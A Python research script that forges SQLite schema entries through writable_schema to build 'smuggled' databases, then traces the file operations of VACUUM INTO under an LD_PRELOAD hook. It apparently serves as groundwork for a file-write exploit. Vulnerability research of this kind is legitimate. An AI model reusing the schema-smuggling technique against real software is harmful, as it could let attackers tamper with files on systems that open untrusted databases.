#!/usr/bin/env python3
"""exp_plain.py - plain flow (no corruption): which files SQLite 3.54.0 opens,
creates and deletes during `VACUUM main INTO` on a smuggled READONLY DB.
Uses WORK/vacflow (src/probe/vacuum_probe.c, plain build) + WORK/trace_fs.so.
"""
import os, shutil, sqlite3, subprocess, sys
HERE = os.path.dirname(os.path.abspath(__file__))
WORK = os.environ.get('WORK', '/tmp/rootfilewrite')
LOGS = os.path.abspath(os.path.join(HERE, '..', 'logs'))
P = os.path.join(WORK, 'plain')
os.makedirs(P, exist_ok=True)
os.makedirs(LOGS, exist_ok=True)

SEL = {
    'base':  "SELECT 42 AS v",
    'union': "SELECT x FROM main.victim UNION SELECT x+1 FROM main.victim",
    'sort':  ("SELECT printf('%060d', x) AS s FROM "
              "(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x<120000) SELECT x FROM c) "
              "ORDER BY substr(s,20,10) DESC"),
}

def build(path, sel):
    if os.path.exists(path):
        os.remove(path)
    con = sqlite3.connect(path)
    con.executescript("CREATE VIEW pwn AS SELECT 1 AS z; CREATE TABLE victim(x); INSERT INTO victim VALUES(5); PRAGMA writable_schema=ON;")
    con.execute("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,?)",
                ("CREATE TABLE IF NOT EXISTS pwn AS " + sel,))
    con.commit(); con.execute("PRAGMA writable_schema=RESET"); con.commit(); con.close()

for name, sel in SEL.items():
    db = os.path.join(P, 'p_%s.db' % name)
    out = os.path.join(P, 'o_%s.db' % name)
    build(db, sel)
    for f in (out, out + '-journal'):
        if os.path.exists(f):
            os.remove(f)
    log = os.path.join(LOGS, 'plain_%s.fs.log' % name)
    if os.path.exists(log):
        os.remove(log)
    env = dict(os.environ, NBRFW_LOG=log, LD_PRELOAD=os.path.join(WORK, 'trace_fs.so'))
    r = subprocess.run([os.path.join(WORK, 'vacflow'), 'run', db, out], capture_output=True, text=True, env=env, timeout=300)
    open(os.path.join(LOGS, 'plain_%s.out' % name), 'w').write(r.stdout + r.stderr)
    print('=== %s: %s' % (name, r.stdout.strip().splitlines()[-1] if r.stdout.strip() else r.returncode))
    for l in open(log).read().splitlines():
        if 'plain/' in l or '/var/tmp' in l or 'etilqs' in l or 'rfw_chosen' in l:
            print('   ', l)
